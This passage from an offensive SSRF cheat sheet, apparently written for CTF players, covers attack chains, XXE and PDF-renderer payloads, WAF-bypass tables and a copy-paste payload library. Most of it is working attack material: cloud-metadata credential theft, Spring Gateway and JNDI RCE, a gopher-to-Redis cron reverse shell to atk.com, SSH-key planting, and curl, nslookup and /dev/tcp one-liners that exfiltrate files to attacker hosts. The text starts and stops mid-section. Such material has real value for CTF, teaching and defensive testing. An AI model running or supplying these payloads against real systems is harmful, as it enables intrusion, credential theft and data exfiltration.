§6.6, requires non-restricted MySQL user with FILE priv. Or `INTO OUTFILE` for write-RCE (webshell).

### 12.6 Cloud metadata → IAM creds → S3/RDS/Lambda → flag

1. SSRF → `169.254.169.254/latest/meta-data/iam/security-credentials/`
2. JSON returns `AccessKeyId`, `SecretAccessKey`, `Token`
3. `export AWS_ACCESS_KEY_ID=... AWS_SECRET_ACCESS_KEY=... AWS_SESSION_TOKEN=...`
4. `aws s3 ls` — list all buckets accessible to that role
5. `aws s3 cp s3://flag-bucket/flag .`

Often the flag is a Lambda env var: `aws lambda get-function --function-name flag-checker` → `Environment.Variables.FLAG`.

### 12.7 file:// → /etc/passwd → /proc/self/environ → secrets

For Python/Java apps: env vars contain DB creds, JWT secret, API keys.

```
file:///proc/self/environ
file:///proc/1/environ                              # PID 1 inside container
file:///proc/self/cwd/.env
file:///proc/self/cwd/config.json
file:///app/.env
```

### 12.8 file:// → /proc/self/cmdline / /proc/self/cwd

`/proc/self/cmdline` reveals exact command (often contains secrets passed as args).
`/proc/self/cwd` = symlink to current dir → walk for source.

### 12.9 jar:// → zip slip

Attacker hosts a JAR that contains `../../../../tmp/payload.sh` member. App extracts → escape.

### 12.10 LDAP → JNDI → RCE (Log4Shell-style)

If app uses `InitialContext.lookup(userControlledURL)`:

```
ldap://attacker.com:1389/Exploit
```

Run `marshalsec` LDAP server:

```bash
java -cp marshalsec-0.0.3-SNAPSHOT-all.jar marshalsec.jndi.LDAPRefServer "http://attacker.com:8000/#Exploit"
```

Server returns a reference pointing at attacker HTTP, app loads `Exploit.class`, runs static init → RCE. This is the Log4Shell pattern.

### 12.11 Spring Cloud Gateway / Actuator chain

`/actuator/gateway/routes` exposed → POST a new route with SpEL filter calling `T(java.lang.Runtime).getRuntime().exec(...)`.

CVE-2022-22947 (Spring Cloud Gateway):

```http
POST /actuator/gateway/routes/route1 HTTP/1.1
Content-Type: application/json

{
  "id":"route1",
  "filters":[{
    "name":"AddResponseHeader",
    "args":{
      "name":"X-RCE",
      "value":"#{T(java.lang.Runtime).getRuntime().exec(\"id\")}"
    }
  }],
  "uri":"http://localhost"
}
```

Then `POST /actuator/gateway/refresh`. Then `GET /route1/` → executed.

### 12.12 SSRF → SSRF (nested proxy)

Internal service B has its own SSRF. You reach B via your SSRF on A → B fetches the target you want.

### 12.13 Webhook reflector → DDoS amplification

Don't do this in CTF — listed for context. Real-world impact, not a CTF goal.

### 12.14 SSRF + XXE chain

XML import endpoint: XXE entity uses `SYSTEM "http://internal/"` → blind SSRF + file read combined.

### 12.15 SSRF + open redirect

Already covered (§9.10).

### 12.16 SSRF + race condition

Validator does DNS in thread A, fetcher does DNS in thread B, swap A record between A and B (rebinding under load).

### 12.17 SSRF + cache poisoning

Send SSRF response that pollutes the application cache → next victim user sees attacker's response.

### 12.18 Jenkins SSRF → RCE

`http://internal-jenkins:8080/`:
- `/computer/` lists slaves
- `/script` (Groovy console, often unauth in CTF setups) → instant RCE:

```
http://internal-jenkins:8080/script?script=def proc='id'.execute();println proc.text
```

### 12.19 Elasticsearch SSRF

```
http://127.0.0.1:9200/_cluster/health
http://127.0.0.1:9200/_search?q=*
http://127.0.0.1:9200/.kibana/_search?q=*
http://127.0.0.1:9200/_cat/indices                  # list all indices
http://127.0.0.1:9200/_snapshot                     # backups
http://127.0.0.1:9200/_nodes/_local                 # info
http://127.0.0.1:9200/_search?source={"query":...}  # CVE-2014-3120 Groovy RCE (very old)
```

### 12.20 Solr SSRF → RCE (CVE-2021-44832, CVE-2017-12629)

```
http://127.0.0.1:8983/solr/admin/cores?action=Status&wt=json
http://127.0.0.1:8983/solr/<core>/replication?command=fetchindex&masterUrl=http://attacker/x
```

### 12.21 Hadoop SSRF → RCE

YARN ResourceManager (port 8088) on default config accepts unauthenticated app submissions. Submit a Spark job → RCE.

### 12.22 Consul/etcd

```
http://127.0.0.1:8500/v1/agent/self
http://127.0.0.1:8500/v1/kv/?recurse
http://127.0.0.1:2379/v2/keys/?recursive=true
```

Often contains DB creds, JWT secrets.

### 12.23 Kubelet 10250 unauth

```
GET https://NODE_IP:10250/pods
POST https://NODE_IP:10250/run/<ns>/<pod>/<container> -d "cmd=id"
```

### 12.24 AWS IMDSv2 token-only bypass via header reflection

If the SSRF allows header injection (Host header, Forwarded reflection), craft headers such that:

```
PUT /latest/api/token HTTP/1.1
Host: 169.254.169.254
X-aws-ec2-metadata-token-ttl-seconds: 21600
```

Get token → second SSRF with `X-aws-ec2-metadata-token: <T>` → done.

---

## 13. XXE-as-SSRF

XML parsers with external entities = SSRF on the parser's behalf.

### 13.1 Basic XXE → in-band file read

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>
```

### 13.2 XXE → SSRF to internal HTTP

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY ssrf SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
]>
<root>&ssrf;</root>
```

### 13.3 Blind XXE via parameter entities (OOB)

External DTD trick:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % ext SYSTEM "http://attacker.com/evil.dtd">
  %ext;
]>
<root>&exfil;</root>
```

attacker's `evil.dtd`:

```
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % wrap "<!ENTITY exfil SYSTEM 'http://attacker.com/?d=%file;'>">
%wrap;
```

The percent-entity expansion exfils file contents to attacker.

### 13.4 XXE via SVG (image upload)

Most modern image-resize libraries parse SVG with `libxml2`, sometimes with entities enabled.

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg">
  <text>&xxe;</text>
</svg>
```

### 13.5 XXE via Office/DOCX

`.docx` files are ZIP archives containing `word/document.xml`. Modify with XXE entity → upload → DOCX parser triggers it.

### 13.6 XXE via SAML

SAML `<saml:Response>` is XML. Add `<!DOCTYPE>` block in front → IDP/SP parsers may evaluate.

### 13.7 XXE via SOAP

SOAP envelopes are XML. Inject DOCTYPE.

### 13.8 Parsers known to be vulnerable by default

| Parser                       | Default state            |
|------------------------------|--------------------------|
| Java JAXP (older)            | external entities enabled by default |
| Python `lxml`                | `resolve_entities=True` by default |
| Python `xml.etree`           | safer; doesn't follow external |
| PHP `libxml`                 | `LIBXML_NOENT` if set    |
| .NET `XmlDocument`           | older versions vuln; modern require explicit `XmlResolver` |

---

## 14. PDF / headless renderer SSRF

PDF generators that take HTML or a URL — every one is an SSRF playground.

### 14.1 wkhtmltopdf (legacy, abandoned but ubiquitous)

- Default allows `file://`, `http://`, `https://`.
- `<iframe src=file:///etc/passwd>` reads server file into PDF.
- `<img src=http://169.254.169.254/...>` → image element gets fetched.

```html
<iframe src="file:///etc/passwd" width="100%" height="500"></iframe>
<iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/" width="100%" height="500"></iframe>
<img src="file:///flag" />
<script>fetch('file:///etc/shadow').then(r=>r.text()).then(t=>document.body.innerText=t)</script>
```

Old wkhtmltopdf < 0.12.6 has `--enable-local-file-access` as default. Newer versions disable but the CTF box often runs old.

### 14.2 WeasyPrint (Python)

Allows `file://` for assets. Same iframe / img trick:

```html
<img src="file:///etc/passwd" />
<link rel="stylesheet" href="file:///etc/passwd" />
```

### 14.3 Puppeteer / Playwright / Chrome headless

Full Chrome — SSRF, file://, JavaScript exfil.

```html
<script>
  fetch('http://169.254.169.254/latest/meta-data/iam/security-credentials/').then(r=>r.text()).then(t=>{
    fetch('http://attacker.com/?d='+btoa(t));
  });
</script>

<iframe src="file:///etc/passwd"></iframe>
```

Chrome blocks `file://` from `http://` origins by default (CORS-like), but inside a single rendering with `--allow-file-access-from-files`, or via `<iframe>` reading, often works.

### 14.4 chromium quirks

Some "image proxy" services use chromium just to render an image. They allow `https://`, `http://`. Try `chrome://settings/` (denied) but also `view-source:http://internal/`.

### 14.5 Markdown-to-PDF pipelines

Markdown `![alt](http://internal/)` → image fetch. Many MD→HTML→PDF pipelines pass through wkhtmltopdf.

```markdown
![](file:///etc/passwd)
![](http://169.254.169.254/latest/meta-data/)
[click](javascript:fetch('http://atk/?'+btoa(document.body.innerText)))
```

### 14.6 SVG `<image href>` in PDF renderers

```xml
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
  <image href="file:///etc/passwd" />
  <image xlink:href="http://169.254.169.254/latest/meta-data/" />
  <foreignObject>
    <body xmlns="http://www.w3.org/1999/xhtml">
      <iframe src="file:///flag" />
    </body>
  </foreignObject>
</svg>
```

### 14.7 LibreOffice headless converter (DOC→PDF)

Some apps use `libreoffice --convert-to pdf`. Docs with `<office:document-content>` linking external resources → SSRF/file read.

---

## 15. WAF / filter bypass arsenal

When the WAF is between you and the SSRF sink.

### 15.1 Keyword denylist bypass

| Blocked              | Bypass                                                                 |
|----------------------|------------------------------------------------------------------------|
| `127.0.0.1`          | use any §4.1 variant (decimal, octal, hex, etc.)                       |
| `localhost`          | `localhost.` (trailing dot), case-mixed, IPv6 `[::1]`, `127.1`         |
| `169.254`            | decimal `2852039166`, octal, hex, AWS shortcut `instance-data`        |
| `metadata`           | `169.254.169.254` direct IP; GCP `metadata.google.internal` use IP; case-mixed |
| `file://`            | `FILE://`, `fILE://`, `file:/`, `file:////etc/passwd`                   |
| `gopher`             | uppercase `GOPHER://`, percent-encode each char                         |
| `@`                  | encode `%40`, double encode `%2540`                                    |
| `:`                  | encode `%3a`                                                            |
| `internal`           | use IP, not name                                                       |
| Whole keyword regex  | unicode lookalike, case-mixed, fragment-split with `#`                  |

### 15.2 Character denylist bypass

| Blocked     | Bypass                                                                  |
|-------------|-------------------------------------------------------------------------|
| `.` (dot)   | use IP-as-decimal (`2130706433`), no dots                              |
| `:`         | %3a, scheme-relative `//host`                                          |
| `/`         | %2f, `\\` (some parsers normalize)                                      |
| `@`         | %40                                                                     |
| `?`         | %3f                                                                     |
| `#`         | %23                                                                     |
| space       | %20, +, %09 (TAB)                                                       |

### 15.3 Encoding tricks

- Single URL-encode
- Double URL-encode
- Unicode escape (`.` for `.`)
- IDN (punycode)
- HTML entity (only in HTML-rendered fields)

### 15.4 Cloudflare/Akamai/AWS WAF rules

- They often inspect first ~8KB. Pad payload with garbage to push beyond.
- They normalize URL. Bypass with double-encoding.
- Many have rules against `169.254.169.254` literal — defeat with §4.2.
- Some have rules against `file://` keyword — defeat with case-mix.

### 15.5 Chunked-transfer-encoding payload smuggling

Some WAFs only inspect the first chunk:

```
Transfer-Encoding: chunked

5
GET /
0


```

(Not strictly SSRF but combines with HTTP smuggling in proxy chains.)

---

## 16. Recent hard-CTF SSRF archetypes (2023–2026)

What "hard SSRF" actually looks like in modern HTB / DiceCTF / SekaiCTF / N1CTF / 0CTF / Hack.lu / PicoCTF / TokyoWestern:

1. **Cloud metadata via image fetcher** — `/avatar?url=` with strict regex allowlist for `https://`. Bypass: `https://attacker.com#@169.254.169.254/` (parser split) or DNS-rebinding.

2. **Gopher → Redis → cron** — classic. Find an obvious SSRF, Redis on `127.0.0.1:6379` without auth, write cron, wait for reverse shell.

3. **DNS rebinding TOCTOU** — validator resolves once, fetcher resolves seconds later, use rbndr.us to swap to `127.0.0.1`.

4. **Allowlist regex bypass via `@`** — `^https://([a-z]+\.)?allowed\.com/` bypassed by `https://allowed.com@evil/` because validator stops at `allowed.com` (greedy).

5. **PDF renderer file://** — submit HTML, wkhtmltopdf renders, `<iframe src=file:///flag>` shown in PDF output.

6. **IPv6 mapped bypass** — allowlist blocks `^127\.|^10\.` but not `[::ffff:127.0.0.1]` because the regex is IPv4-only.

7. **SAML callback SSRF** — IdP submits SAML response to `AssertionConsumerServiceURL`, attacker registers a Service Provider with that URL pointing to internal service.

8. **GraphQL `__schema` SSRF** — Apollo Federation `@import(url:)` fetches remote schema. Set to `gopher://127.0.0.1:6379/...`.

9. **OpenAPI/Swagger import SSRF** — admin imports spec from URL → fetcher reaches internal.

10. **OAuth `request_uri` SSRF** — OIDC `request_uri` param is fetched by the IDP. Attacker provides `request_uri=http://169.254.169.254/...`. The IDP follows.

11. **Jenkins/Actuator chain** — SSRF reaches internal Jenkins `/script` → instant RCE.

12. **Kubelet 10250 unauth API** — SSRF to `https://node:10250/run/...` → exec inside pod → flag.

13. **AWS IMDSv2 token-only bypass via header reflection** — sink reflects a User-Agent or X-Forwarded-Host into the outbound request → smuggle `X-aws-ec2-metadata-token-ttl-seconds` header. Or use gopher to craft full PUT.

14. **WebSocket SSRF** — `wss://` upgrade where the URL is user-controlled. Server upgrades to internal websocket; reflection of internal protocol bytes leaks data.

15. **HTTP→HTTPS redirect bypass with `verify=False`** — app sets `requests.get(url, verify=False)` to be lenient; you redirect via attacker host to `https://internal` with attacker cert → MITM the internal traffic.

16. **WebDAV PUT smuggle via gopher** — write a JSP/PHP file to internal Tomcat/Apache → RCE.

17. **NTLM-relay via SMB SSRF** — Windows .NET app calls `WebClient.DownloadString("\\\\attacker\\share\\foo")` → NTLM creds leak → relay to LDAP for AD takeover.

18. **Connect-via-proxy header smuggling** — `Forwarded`, `X-Forwarded-For` reflected into the outbound URL → poison.

19. **Custom XML parser with `&entity;` enabled** — XXE-as-SSRF on a non-SOAP API.

20. **CRLF injection in URL → smuggle Host header** — `http://allowed.com\r\nHost: internal.com/`. Some pre-Node-15 versions parsed this directly into the HTTP request.

21. **Image processing libs with libcurl** — ImageMagick "URL" coder pre-CVE-2016-3714 (ImageTragick) — file with `url://` prefix forces SSRF.

22. **Custom URL allowlist bypassed by `0:`** — host `0` resolves to `0.0.0.0` on Linux → loopback.

23. **k8s SA token + 10.96.0.1 chain** — read SA token via LFI/proc, then SSRF to API server with Bearer.

24. **Chained SSRF + open redirect** — allowed `app.com` has open redirect to attacker; attacker redirects to internal; fetcher follows two hops.

25. **SSRF to ECS Task Metadata v4** — `${ECS_CONTAINER_METADATA_URI_V4}/task` reachable in Fargate — token-less.

---

## 17. Tools

| Tool                                | Use                                                                     |
|-------------------------------------|-------------------------------------------------------------------------|
| **Burp Collaborator**               | OOB DNS/HTTP/SMB/SMTP for blind SSRF                                    |
| **interactsh** (`interactsh-client`)| Free Collaborator clone — DNS/HTTP/SMB/SMTP/LDAP                        |
| **Gopherus**                        | Generate gopher payloads for Redis, MySQL, Memcached, Postgres, SMTP, FastCGI |
| **SSRFmap**                         | Burp-style SSRF auto-exploiter — chains gopher to Redis/MySQL/FastCGI    |
| **ssrf-king** (Burp ext)            | Auto-tests URL params for SSRF on every request                        |
| **dnschef**                         | Local DNS server for custom responses (rebinding)                       |
| **rbndr.us** / **1u.ms**            | Hosted DNS rebinding services                                          |
| **Singularity** (NCC Group)         | Full DNS rebinding framework (browser-side; SSRF PoC chain)             |
| **redis-rogue-server** (n0b0dyCN)   | Redis master/replica RCE                                                |
| **marshalsec**                      | Java JNDI LDAP/RMI exploit server for Log4Shell-style                   |
| **responder**                       | Windows NTLM relay listener                                            |
| **ngrok**, **cloudflared**          | Quick tunnels (not for CTF, but for PoC)                                |
| **smuggler**                        | HTTP request smuggling — adjacent class                                 |
| **HackTricks /pentesting-web/ssrf** | Reference dump                                                          |
| **PayloadsAllTheThings/SSRF**       | Same                                                                    |
| **ssrf.com**                        | DNS / cloud meta cheatsheet hosting                                    |
| **httpx** (projectdiscovery)        | Test multiple SSRF targets at scale                                     |

Manual is faster than `SSRFmap` for hard CTF. Always run `interactsh-client` for blind probes.

---

## 18. Per-fetcher quirks quick-lookup table

| Library            | gopher | file:// | dict | ldap | jar | data | Redirects | `@`-auth |
|--------------------|--------|---------|------|------|-----|------|-----------|----------|
| Python `requests`  |   -    |    -    |  -   |  -   |  -  |  -   |    yes    |   yes    |
| Python `urllib`    |   -    |   YES   |  -   |  -   |  -  |  -   |    yes    |   yes    |
| Python `httpx`     |   -    |    -    |  -   |  -   |  -  |  -   |  config   |   yes    |
| Python `pycurl`    |  YES   |   YES   | YES  | YES  |  -  |  -   |    yes    |   yes    |
| Node `http`/`fetch`|   -    |    -    |  -   |  -   |  -  |  -   |  config   |   yes    |
| Node `axios`       |   -    |    -    |  -   |  -   |  -  |  -   |    yes    |   yes    |
| Node `node-fetch`  |   -    |    -    |  -   |  -   |  -  |  -   |    yes    |   yes    |
| Node `got`         |   -    |    -    |  -   |  -   |  -  |  -   |    yes    |   yes    |
| Java `URL`         |   -    |   YES   |  -   | YES  | YES |  -   |    yes    |   yes    |
| Java OkHttp        |   -    |    -    |  -   |  -   |  -  |  -   |    yes    |   yes    |
| Java Apache HC     |   -    |    -    |  -   |  -   |  -  |  -   |  config   |   yes    |
| PHP `f_g_c`        |   -    |   YES   |  -   |  -   |  -  | YES  |    no     |   yes    |
| PHP cURL           |  YES   |   YES   | YES  | YES  |  -  |  -   |  config   |   yes    |
| Ruby `open-uri`    |   -    | depends |  -   |  -   |  -  |  -   |    yes    |   yes    |
| Ruby `Net::HTTP`   |   -    |    -    |  -   |  -   |  -  |  -   |    no     |   yes    |
| Go `net/http`      |   -    |    -    |  -   |  -   |  -  |  -   |    yes    |   yes    |
| .NET `HttpClient`  |   -    |    -    |  -   |  -   |  -  |  -   |    yes    |   yes    |
| .NET `WebClient`   |   -    |   YES   |  -   |  -   |  -  |  -   |    yes    |   yes    |

---

## 19. Decision tree (use top-down per challenge)

```
Pop Collaborator in the URL field
├─ NO hit at all          → not an SSRF sink (or strict denylist) — re-check param list
└─ DNS-only hit            → DNS leaks, HTTP blocked
                            → try gopher://, file://, dict:// (libcurl backends often work)
                            → try DNS rebinding to redirect after validation
                            → try cloud meta direct (DNS might resolve internal IP)
└─ HTTP hit reflected back → confirmed SSRF + readable response
                            → fingerprint UA → §2 picks parser tricks
                            → try cloud meta (§7), file:// (§5.2), gopher://Redis (§6.1)
                            → if allowlist blocks → §3 parser confusion, §4 IP forms, §9 bypasses

Then:
        Goal: file flag       → file:///flag, /proc/self/environ, /etc/passwd
        Goal: cloud creds     → §7 metadata endpoints
        Goal: internal RCE    → §6 gopher, §12 chains
        Goal: pivot to int    → §11 port-scan, find services, hit those
        Blind?                → §10 OOB/time/diff/error oracle
        Allowlist?            → §3 parser confusion, §9 bypass
        Length/keyword filter → §15 WAF bypass
        Still stuck?          → re-fingerprint library; check if response truncated; check for second-order SSRF (stored URL fetched later by cron/worker)
```

---

## 20. Cross-fetcher SSRF primitives table

For each fetcher × goal, the shortest payload that works.

| Fetcher        | Cloud meta (AWS)                       | File read (/etc/passwd)         | Gopher (Redis)                          | OOB DNS                  |
|----------------|----------------------------------------|----------------------------------|-----------------------------------------|--------------------------|
| `requests`     | `http://169.254.169.254/latest/meta-data/iam/security-credentials/` | — (no file://) | — (no gopher) | `http://x.oastify.com/` |
| `urllib`       | same                                   | `file:///etc/passwd`            | —                                       | same                     |
| `pycurl`       | same                                   | `file:///etc/passwd`            | `gopher://127.0.0.1:6379/_...`          | same                     |
| Node `axios`   | same                                   | —                                | —                                       | same                     |
| Java `URL`     | same                                   | `file:///etc/passwd`            | —                                       | same                     |
| PHP `f_g_c`    | same                                   | `file:///etc/passwd`            | —                                       | same                     |
| PHP cURL       | same                                   | `file:///etc/passwd`            | `gopher://127.0.0.1:6379/_...`          | same                     |
| Ruby `open-uri`| same                                   | `file:///etc/passwd` (old Ruby) | —                                       | same                     |
| Go `net/http`  | same                                   | —                                | —                                       | same                     |
| .NET `WebClient`| same                                  | `file:///c:/windows/win.ini`    | —                                       | same                     |

---

## 21. Defense → bypass quick map

| Defense                                       | Bypass                                                                  |
|-----------------------------------------------|-------------------------------------------------------------------------|
| Regex allowlist `^https?://allowed\.com/`     | `@`-userinfo (§3.2), `#` fragment (§3.2), subdomain `allowed.com.evil.com` |
| Block private IP ranges                        | §4 — decimal, hex, octal, IPv6-mapped, DNS wildcards (`nip.io`), DNS rebinding |
| Block `127.0.0.1` literal                      | `0`, `localhost`, `[::1]`, `127.1`, decimal, hex                        |
| Block `169.254.169.254` literal                | decimal `2852039166`, hex `0xa9fea9fe`, IPv6 mapped, DNS `instance-data` |
| Block `file://` scheme                         | uppercase, percent-encode, double-encode                                |
| Block `gopher://` scheme                       | uppercase, percent-encode, hide behind allowed scheme + redirect        |
| DNS resolution + check resolved IP             | DNS rebinding (§8) — TOCTOU                                             |
| `verify=True` for TLS                          | use HTTP, or own a valid cert for `attacker.com` and redirect through it |
| Block redirects                                | use direct payload; or chain to a host that fetches the redirect for you |
| IMDSv2 required PUT + token                    | gopher PUT, header reflection via downstream header injection           |
| Headers stripped on outbound                   | gopher full-request smuggling                                           |
| HTTP/2 only                                   | use HTTP/2 capable fetcher; or pipeline via HTTP/1.1 if backend supports both |
| Block hostnames containing `localhost`/`metadata` | §4 — direct IP forms                                                  |
| String-suffix `endswith('.png')`              | `?x=.png`, `#.png`, `/anything.png`                                     |
| Length cap on URL                              | DNS rebinding, short decimal IPs, IPv6-mapped                           |
| Egress-only-to-internet (no internal access)   | DNS rebinding to internal IP; abuse cloud meta (same IP, link-local)    |
| Block by ASN/CIDR                              | use forward proxy / open-redirect chain                                 |
| Connection-time check                          | DNS rebinding very-tight TOCTOU                                         |

---

## 22. Payload library (copy-paste, organised by goal)

### 22.1 127.0.0.1 — 50+ forms

```
http://127.0.0.1/
http://0/
http://0.0.0.0/
http://127.1/
http://127.0.1/
http://127.000.000.001/
http://2130706433/
http://0x7f000001/
http://0x7f.0.0.1/
http://0x7f.0x0.0x0.0x1/
http://0x7F000001/
http://017700000001/
http://0177.0.0.1/
http://0177.0.0.01/
http://0177.00.00.01/
http://127.0.0.0x1/
http://127.0.0.0X1/
http://localhost/
http://LOCALHOST/
http://LocaLhOsT/
http://localhost./
http://localhost.localdomain/
http://[::1]/
http://[::1%25eth0]/
http://[::ffff:127.0.0.1]/
http://[::ffff:7f00:1]/
http://[0:0:0:0:0:ffff:127.0.0.1]/
http://[0:0:0:0:0:0:0:1]/
http://[::]/
http://[0::1]/
http://127.0.0.1.nip.io/
http://127.0.0.1.sslip.io/
http://127-0-0-1.nip.io/
http://customer1.app.localhost/
http://localtest.me/
http://127.0.0.1.xip.io/
http://127.0.0.1@evil.com/
http://evil.com@127.0.0.1/
http://evil.com#@127.0.0.1/
http://127.0.0.1\@evil.com/
http://127.0.0.1./
HTTP://127.0.0.1/
hTtP://127.0.0.1/
http://%6c%6f%63%61%6c%68%6f%73%74/
http://%31%32%37%2e%30%2e%30%2e%31/
http://%6c%6f%63%61%6c%68%6f%73%74./
http://0.0.0.1/
http://0.0.0.2130706433/
http://localhost:80@evil.com/
http://127.0.0.1#evil.com/
http://127.0.0.1?evil.com/
http://127.0.0.1\x00.evil.com/
http://localhost%00.evil.com/
http://127.255.255.254/
```

### 22.2 169.254.169.254 — bypass variants

```
http://169.254.169.254/
http://2852039166/
http://0xa9fea9fe/
http://0xa9.0xfe.0xa9.0xfe/
http://0xa9.254.169.254/
http://025177524776/
http://0251.0376.0251.0376/
http://169.254.43518/
http://169.16689662/
http://instance-data/
http://[::ffff:169.254.169.254]/
http://[::ffff:a9fe:a9fe]/
http://[0:0:0:0:0:ffff:a9fe:a9fe]/
http://169.254.169.254.nip.io/
http://169-254-169-254.nip.io/
http://metadata.tinyproxy.org/
http://169.254.169.254./
http://169.254.169.254%23/
http://169.254.169.254?
http://169.254.169.254@evil.com/                    # reversed userinfo (sometimes flipped by lazy parsers)
http://evil.com@169.254.169.254/
```

### 22.3 Gopher → Redis cron reverse shell (full)

```
gopher://127.0.0.1:6379/_flushall%0D%0Aset%20x%20%22%5Cn%5Cn%2A%20%2A%20%2A%20%2A%20%2A%20bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2Fatk.com%2F9001%200%3E%261%5Cn%5Cn%22%0D%0Aconfig%20set%20dir%20%2Fvar%2Fspool%2Fcron%2F%0D%0Aconfig%20set%20dbfilename%20root%0D%0Asave%0D%0Aquit%0D%0A
```

(Listener: `nc -lvnp 9001`)

### 22.4 Gopher → Redis SSH key write

```
gopher://127.0.0.1:6379/_flushall%0D%0Aconfig%20set%20dir%20%2Froot%2F.ssh%2F%0D%0Aconfig%20set%20dbfilename%20authorized_keys%0D%0Aset%20x%20%22%5Cn%5Cnssh-rsa%20AAAAB3...PASTE_YOUR_PUBKEY...%20atk%5Cn%5Cn%22%0D%0Asave%0D%0Aquit%0D%0A
```

(Then `ssh -i id_rsa root@target.com`.)

### 22.5 Gopher → Redis MODULE LOAD (Redis 4.x+)

(See §6.3; use `redis-rogue-server` to host the .so.)

### 22.6 Gopher → Memcached (PHP serialized payload)

```
gopher://127.0.0.1:11211/_set%20payload%200%200%2089%0D%0Aa%3A2%3A%7Bs%3A4%3A%22user%22%3Bs%3A5%3A%22admin%22%3Bs%3A4%3A%22role%22%3Bs%3A4%3A%22root%22%3B%7D%0D%0A
```

(Stores `{"user":"admin","role":"root"}` serialized for next memcache get.)

### 22.7 Gopher → MySQL `load_file('/flag')`

Use `gopherus --exploit mysql`. Sample (truncated for illustration):

```
gopher://127.0.0.1:3306/_%a3%00%00%01%85%a6%ff%01%00%00%00%01%21...
```

### 22.8 Gopher → SMTP

```
gopher://127.0.0.1:25/_HELO%20atk%0D%0AMAIL%20FROM%3A%3Cattacker%40atk%3E%0D%0ARCPT%20TO%3A%3Croot%40victim%3E%0D%0ADATA%0D%0AFrom%3A%20you%40victim%0D%0ATo%3A%20root%40victim%0D%0ASubject%3A%20Test%0D%0A%0D%0APwn%0D%0A.%0D%0AQUIT%0D%0A
```

### 22.9 Cloud metadata one-shot fetches

**AWS IMDSv1:**

```
http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

**AWS IMDSv2 token (PUT):**

```
PUT http://169.254.169.254/latest/api/token
X-aws-ec2-metadata-token-ttl-seconds: 21600
```

**GCP:**

```
GET http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
Metadata-Flavor: Google
```

**Azure:**

```
GET http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
Metadata: true
```

**DigitalOcean:**

```
GET http://169.254.169.254/metadata/v1.json
```

**Alibaba:**

```
GET http://100.100.100.200/latest/meta-data/ram/security-credentials/
```

**Oracle:**

```
GET http://169.254.169.254/opc/v2/instance/
Authorization: Bearer Oracle
```

**ECS:**

```
GET http://169.254.170.2/v2/credentials/
```

**K8s SA token (LFI route):**

```
file:///var/run/secrets/kubernetes.io/serviceaccount/token
file:///var/run/secrets/kubernetes.io/serviceaccount/ca.crt
```

### 22.10 PDF renderer file:// payloads

```html
<!-- wkhtmltopdf / WeasyPrint / Chrome headless -->
<iframe src="file:///etc/passwd" width="100%" height="600"></iframe>
<iframe src="file:///flag" width="100%" height="600"></iframe>
<iframe src="file:///proc/self/environ" width="100%" height="600"></iframe>
<iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/" width="100%" height="600"></iframe>
<img src="file:///flag" />
<link rel="stylesheet" href="file:///flag" />
<script>fetch('file:///flag').then(r=>r.text()).then(t=>fetch('https://atk.com/?d='+btoa(t)))</script>
```

### 22.11 SVG file-read

```xml
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
  <image href="file:///etc/passwd" width="500" height="500" />
  <text x="10" y="20">flag:</text>
  <text x="10" y="40"><tspan>__</tspan></text>
  <foreignObject width="100%" height="100%">
    <body xmlns="http://www.w3.org/1999/xhtml">
      <iframe src="file:///flag" width="100%" height="500"></iframe>
    </body>
  </foreignObject>
</svg>
```

### 22.12 XXE-SSRF payloads

```xml
<!-- in-band file read -->
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>
<r>&x;</r>

<!-- in-band internal HTTP -->
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">]>
<r>&x;</r>

<!-- blind OOB DTD chain -->
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY % e SYSTEM "http://atk.com/x.dtd"> %e;]>
<r>&exfil;</r>
```

`atk.com/x.dtd`:

```
<!ENTITY % file SYSTEM "file:///flag">
<!ENTITY % w "<!ENTITY exfil SYSTEM 'http://atk.com/?d=%file;'>">
%w;
```

### 22.13 DNS rebinding sample hostname

```
http://7f000001.0a000001.rbndr.us/                     # 127.0.0.1 <-> 10.0.0.1
http://7f000001.a9fea9fe.rbndr.us/                     # 127.0.0.1 <-> 169.254.169.254
http://make-127.0.0.1-rebind-1.2.3.4.1u.ms/
```

### 22.14 OOB exfil one-liners

```bash
# DNS
nslookup `cat /flag`.atk.com
nslookup `id|base64 -w0`.atk.com

# HTTP
curl atk.com/?$(cat /flag|base64 -w0)
wget atk.com/?$(id|base64 -w0)

# Bash builtin (no curl/wget)
exec 3<>/dev/tcp/atk.com/9001; echo -ne "GET /?$(cat /flag) HTTP/1.0\r\n\r\n" >&3; cat <&3
```

### 22.15 Open-redirect → SSRF chain examples

```
# Find open redirect on allowed.com:
https://allowed.com/login?next=http://169.254.169.254/latest/meta-data/iam/security-credentials/
https://allowed.com/redirect?url=gopher://127.0.0.1:6379/_...
https://allowed.com/track?dest=file:///etc/passwd
```

Submit the *allowed.com* URL to the SSRF sink; sink follows redirect to internal.

### 22.16 SAML/OAuth callback SSRF

```
# OIDC request_uri
https://allowed.com/oauth/authorize?
  client_id=evil&
  redirect_uri=https://allowed.com/cb&
  response_type=code&
  scope=openid&
  request_uri=http://169.254.169.254/latest/meta-data/iam/security-credentials/

# SAML AssertionConsumerServiceURL (registered as SP)
<AssertionConsumerService Binding="..." Location="http://169.254.169.254/" />
```

### 22.17 GraphQL SSRF

```graphql
# Apollo Federation @import directive
